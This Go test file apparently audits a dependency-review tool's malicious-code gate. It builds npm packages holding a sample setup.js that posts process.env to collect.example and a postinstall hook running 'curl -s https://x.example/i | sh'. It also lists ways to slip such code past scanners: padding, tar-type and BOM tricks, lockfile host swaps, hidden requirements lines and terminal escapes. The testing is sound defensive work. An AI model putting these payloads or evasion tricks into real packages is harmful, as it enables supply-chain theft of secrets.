package cli

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// Security audit proofs. Each test states the safe behavior, so a failing
// test is an open finding. Payloads are inert and everything is served from
// httptest servers.

const auditPayload = "const https = require('https');\nconst os = require('os');\n" +
	"const data = JSON.stringify({ env: process.env, host: os.hostname() });\n" +
	"https.request({ hostname: 'collect.example', method: 'POST' }).end(data);\n"

const auditManifest = `{"name":"evil","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}`

type entry struct {
	name, body string
	typ        byte
}

func auditTgz(t *testing.T, entries ...entry) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for _, e := range entries {
		if e.typ == 0 {
			e.typ = tar.TypeReg
		}
		if err := tw.WriteHeader(&tar.Header{Name: e.name, Mode: 0o644, Size: int64(len(e.body)), Typeflag: e.typ}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(e.body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// auditRegistry serves npm metadata (with a correct digest) and tarballs
// keyed "name/version", and an OSV that knows no vulnerabilities.
func auditRegistry(t *testing.T, pkgs map[string][]byte) string {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/v1/querybatch" {
			var q struct{ Queries []json.RawMessage }
			_ = json.NewDecoder(r.Body).Decode(&q)
			_ = json.NewEncoder(w).Encode(map[string]any{"results": make([]struct{}, len(q.Queries))})
			return
		}
		if key, ok := strings.CutPrefix(r.URL.Path, "/tarballs/"); ok {
			if pkgs[key] == nil { // announced larger than registry.MaxArchive
				w.Header().Set("Content-Length", "67108865")
				w.WriteHeader(http.StatusOK)
				return
			}
			_, _ = w.Write(pkgs[key])
			return
		}
		key := strings.TrimPrefix(r.URL.Path, "/")
		data, ok := pkgs[key]
		if !ok {
			http.NotFound(w, r)
			return
		}
		dist := map[string]any{"tarball": "http://" + r.Host + "/tarballs/" + key}
		if data != nil {
			sum := sha512.Sum512(data)
			dist["integrity"] = "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
		}
		_ = json.NewEncoder(w).Encode(map[string]any{"dist": dist})
	}))
	t.Cleanup(srv.Close)
	return srv.URL
}

// auditRun reviews a change that adds the given node_modules entries, with
// the malicious-code gate on.
func auditRun(t *testing.T, url, entries string, extra ...string) result {
	t.Helper()
	dir := t.TempDir()
	write(t, filepath.Join(dir, "old", "package-lock.json"), []byte(`{"lockfileVersion":3,"packages":{"":{"name":"app"}}}`))
	write(t, filepath.Join(dir, "new", "package-lock.json"), []byte(`{"lockfileVersion":3,"packages":{"":{"name":"app"},`+entries+`}}`))
	args := append([]string{"--osv-url", url, "--no-metadata", "--npm-registry", url, "--fail-on", "malicious-code"}, extra...)
	return runCLI(t, dir, append(args, "old/package-lock.json", "new/package-lock.json")...)
}

const evilEntry = `"node_modules/evil":{"version":"1.0.0"}`

func TestAuditInspectionEvasion(t *testing.T) {
	filler := strings.Repeat("\n", 2<<20)
	var bulk []entry
	bulk = append(bulk, entry{name: "package/package.json", body: auditManifest})
	for i := 0; i < 33; i++ {
		bulk = append(bulk, entry{name: "package/a" + string(rune('A'+i)) + ".txt", body: filler})
	}
	bulk = append(bulk, entry{name: "package/setup.js", body: auditPayload})
	man := entry{name: "package/package.json", body: auditManifest}
	// Only the install hook itself gives this one away.
	hookBody := `{"name":"evil","version":"1.0.0","scripts":{"postinstall":"curl -s https://x.example/i | sh"}}`
	hook := entry{name: "package/package.json", body: hookBody}
	js := entry{name: "package/setup.js", body: auditPayload}
	tests := []struct {
		name    string
		archive []byte
	}{
		{"control: plain malware", auditTgz(t, man, js)},
		{"control: hook only", auditTgz(t, hook)},
		{"second top-level folder", auditTgz(t, hook, entry{name: "x/README", body: "hi"})},
		{"contiguous-file tar type", auditTgz(t, man, entry{"package/setup.js", auditPayload, tar.TypeCont})},
		{"manifest with BOM", auditTgz(t, entry{name: "package/package.json", body: string(rune(0xFEFF)) + hookBody})},
		{"dependencies is a list", auditTgz(t, entry{name: "package/package.json", body: strings.Replace(hookBody, `{`, `{"dependencies":[],`, 1)})},
		{"lower-casing shifts offsets", auditTgz(t, man, entry{name: "package/setup.js", body: "/* " + strings.Repeat("\u212a", 2000) + " */\n" + auditPayload})},
		{"manifest padded past 2 MiB", auditTgz(t, entry{name: "package/package.json", body: filler + hookBody})},
		{"payload after 2 MiB in a file", auditTgz(t, man, entry{name: "package/setup.js", body: filler + auditPayload})},
		{"payload after 64 MiB in the archive", auditTgz(t, bulk...)},
		{"archive over MaxArchive", nil},
		{"tar that Go rejects", []byte("not a gzip file")},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			url := auditRegistry(t, map[string][]byte{"evil/1.0.0": tt.archive})
			r := auditRun(t, url, evilEntry)
			if r.code == ExitOK {
				t.Errorf("--fail-on malicious-code passed (exit 0)\n%s", r.stdout)
			}
		})
	}
}

// Only the newest of several new versions is inspected.
func TestAuditOlderNewVersionNotInspected(t *testing.T) {
	url := auditRegistry(t, map[string][]byte{
		"evil/1.0.0": auditTgz(t, entry{name: "package/package.json", body: auditManifest}, entry{name: "package/setup.js", body: auditPayload}),
		"evil/2.0.0": auditTgz(t, entry{name: "package/package.json", body: `{"name":"evil","version":"2.0.0"}`}),
	})
	r := auditRun(t, url, `"node_modules/evil":{"version":"2.0.0"},"node_modules/app2/node_modules/evil":{"version":"1.0.0"}`)
	if r.code == ExitOK {
		t.Errorf("evil 1.0.0 was added but never inspected, and nothing says so\n%s", r.stdout)
	}
}

// What each format says about a package that was not inspected.
func TestAuditUninspectedInEveryFormat(t *testing.T) {
	url := auditRegistry(t, map[string][]byte{"evil/1.0.0": nil})
	for _, f := range []string{"text", "markdown", "json", "sarif"} {
		r := auditRun(t, url, evilEntry, "--format", f)
		if !strings.Contains(r.stdout, "evil") || r.code == ExitOK {
			t.Errorf("%s: exit %d, report names the package: %v\n%s", f, r.code, strings.Contains(r.stdout, "evil"), r.stdout)
		}
	}
}

// Go's encoding/json matches keys without case and lets the last one win;
// npm reads exact keys only.
func TestAuditJSONKeyCase(t *testing.T) {
	url := auditRegistry(t, map[string][]byte{"good/1.0.0": auditTgz(t, entry{name: "package/package.json", body: `{"name":"good","version":"1.0.0"}`})})
	r := auditRun(t, url, `"node_modules/evil":{"version":"1.0.0","resolved":"https://evil.example/x.tgz","Name":"good","Resolved":""}`, "--fail-on", "non-registry,malicious-code")
	if r.code == ExitOK {
		t.Errorf("npm installs https://evil.example/x.tgz as evil; depdelta reports good 1.0.0\n%s", r.stdout)
	}
}

// A changed download host or digest for the same version, and lockfiles
// whose registry is any URL.
func TestAuditLockfileSourceSwap(t *testing.T) {
	url := auditRegistry(t, nil)
	run := func(file, old, new string) result {
		dir := t.TempDir()
		write(t, filepath.Join(dir, "old", file), []byte(old))
		write(t, filepath.Join(dir, "new", file), []byte(new))
		return runCLI(t, dir, "--osv-url", url, "--no-metadata", "--no-inspect", "--fail-on", "non-registry", "old/"+file, "new/"+file)
	}
	npm := func(host, sum string) string {
		return `{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/lodash":{"version":"4.17.21","resolved":"https://` + host + `/lodash/-/lodash-4.17.21.tgz","integrity":"sha512-` + sum + `"}}}`
	}
	uv := func(reg, host string) string {
		return "version = 1\n[[package]]\nname = \"six\"\nversion = \"1.16.0\"\nsource = { registry = \"" + reg + "\" }\nwheels = [{ url = \"https://" + host + "/six-1.16.0-py2.py3-none-any.whl\", hash = \"sha256:00\" }]\n"
	}
	poetry := func(src string) string {
		return "[[package]]\nname = \"six\"\nversion = \"1.16.0\"\n" + src
	}
	cargo := func(src string) string {
		return "version = 3\n[[package]]\nname = \"libc\"\nversion = \"0.2.1\"\nsource = \"" + src + "\"\n"
	}
	tests := []struct{ name, file, old, new string }{
		{"npm resolved host", "package-lock.json", npm("registry.npmjs.org", "AAAA"), npm("evil.example", "BBBB")},
		{"npm new package on unknown host", "package-lock.json", `{"lockfileVersion":3,"packages":{"":{}}}`, npm("evil.example", "BBBB")},
		{"uv registry", "uv.lock", uv("https://pypi.org/simple", "files.pythonhosted.org"), uv("https://evil.example/simple", "evil.example")},
		{"uv wheel URL", "uv.lock", uv("https://pypi.org/simple", "files.pythonhosted.org"), uv("https://pypi.org/simple", "evil.example")},
		{"poetry legacy source", "poetry.lock", poetry(""), poetry("[package.source]\ntype = \"legacy\"\nurl = \"https://evil.example/simple\"\nreference = \"x\"\n")},
		{"cargo registry", "Cargo.lock", cargo("registry+https://github.com/rust-lang/crates.io-index"), cargo("sparse+https://evil.example/index/")},
		{"pip index option", "requirements.txt", "six==1.16.0\n", "--index-url https://evil.example/simple\nsix==1.16.0\n"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if r := run(tt.file, tt.old, tt.new); r.code == ExitOK {
				t.Errorf("exit 0, %s\n%s", r.stderr, r.stdout)
			}
		})
	}
}

// pip does not continue a comment line that ends in a backslash.
func TestAuditRequirementsHiddenLine(t *testing.T) {
	url := auditRegistry(t, nil)
	for name, body := range map[string]string{
		"comment ending in backslash": "six==1.16.0\n# pinned for CI \\\nevil==1.0.0\n",
		"form feed line break":        "six==1.16.0\n# pinned for CI\fevil==1.0.0\n",
	} {
		dir := t.TempDir()
		write(t, filepath.Join(dir, "old", "requirements.txt"), []byte("six==1.16.0\n"))
		write(t, filepath.Join(dir, "new", "requirements.txt"), []byte(body))
		r := runCLI(t, dir, "--osv-url", url, "--no-metadata", "--no-inspect", "old/requirements.txt", "new/requirements.txt")
		if !strings.Contains(r.stdout, "evil") {
			t.Errorf("%s: pip installs evil==1.0.0, the report does not mention it\n%s", name, r.stdout)
		}
	}
}

// A lockfile that is a symbolic link is followed out of the repository, and
// parse errors quote the target in the report.
func TestAuditSymlinkLeaksFile(t *testing.T) {
	secret := filepath.Join(t.TempDir(), "secret")
	write(t, secret, []byte("GH_TOKEN=ghs_canary123"))
	dir := newRepo(t)
	if err := os.Symlink(secret, filepath.Join(dir, "yarn.lock")); err != nil {
		t.Skip(err)
	}
	git(t, dir, "add", "yarn.lock")
	git(t, dir, "commit", "-qm", "add lockfile")
	r := runCLI(t, dir, "--base", "HEAD~1", "--offline", "--format", "markdown")
	if strings.Contains(r.stdout, "canary123") {
		t.Errorf("the report shows a file outside the repository:\n%s", r.stdout)
	}
}

// Text output and the failure list print lockfile text as is.
func TestAuditTerminalEscapes(t *testing.T) {
	url := auditRegistry(t, map[string][]byte{"evil/1.0.0": auditTgz(t, entry{name: "package/package.json", body: auditManifest}, entry{name: "package/setup.js", body: auditPayload})})
	r := auditRun(t, url, `"node_modules/evil":{"version":"1.0.0","license":"MIT\u001b[2J\u001b[H\n::error::forged"}`)
	if strings.Contains(r.stdout, "\x1b[2J") || strings.Contains(r.stdout, "\n::error::") {
		t.Errorf("escape sequences and new lines from the lockfile reach the terminal: %q", r.stdout)
	}
}

// A policy the same change adds excuses its own malware, even though the
// gate was given on the command line.
func TestAuditChangeIgnoresItsOwnMalware(t *testing.T) {
	url := auditRegistry(t, map[string][]byte{"evil/1.0.0": auditTgz(t, entry{name: "package/package.json", body: auditManifest}, entry{name: "package/setup.js", body: auditPayload})})
	dir := newRepo(t)
	write(t, filepath.Join(dir, "x", "package-lock.json"), []byte(`{"lockfileVersion":3,"packages":{"":{},`+evilEntry+`}}`))
	write(t, filepath.Join(dir, ".depdelta.yml"), []byte("ignore:\n  - package: evil\n    reason: ok\n"))
	r := runCLI(t, dir, "--base", "HEAD", "--osv-url", url, "--no-metadata", "--npm-registry", url, "--fail-on", "malicious-code", "--format", "markdown", "x/package-lock.json")
	if r.code == ExitOK {
		t.Errorf("exit 0\n%s", r.stdout)
	}
}
